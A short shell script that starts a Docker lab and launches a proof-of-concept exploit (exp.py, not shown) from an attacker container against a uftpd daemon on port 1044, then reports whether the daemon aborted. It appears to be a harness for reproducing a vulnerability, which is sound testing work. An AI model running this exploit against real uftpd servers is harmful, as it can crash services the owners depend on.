#!/bin/sh
set -e
cd "$(dirname "$0")"

trap 'docker compose down -v >/dev/null 2>&1 || true' EXIT

docker compose down -v >/dev/null 2>&1 || true
docker compose up -d --build

i=0
while [ $i -lt 30 ]; do
	if docker compose logs target 2>&1 | grep -q "UFTP version"; then
		break
	fi
	i=$((i + 1))
	sleep 1
done
sleep 1

docker compose exec -T attacker python3 /poc/exp.py target 1044 --section ${SECTION:-4096} || true

sleep 2
echo "--- daemon state after the exploit ---"
STATE=$(docker compose exec -T target sh -c \
	'ps -o stat= -p $(pidof uftpd 2>/dev/null) 2>/dev/null | tr -d " "' 2>/dev/null || true)
case "$STATE" in
	"")   echo "uftpd is gone (aborted)" ;;
	Z*)   echo "uftpd aborted (zombie, state=$STATE)" ;;
	*)    echo "uftpd still running (state=$STATE)" ;;
esac

echo "--- last log lines ---"
docker compose logs --tail 4 target
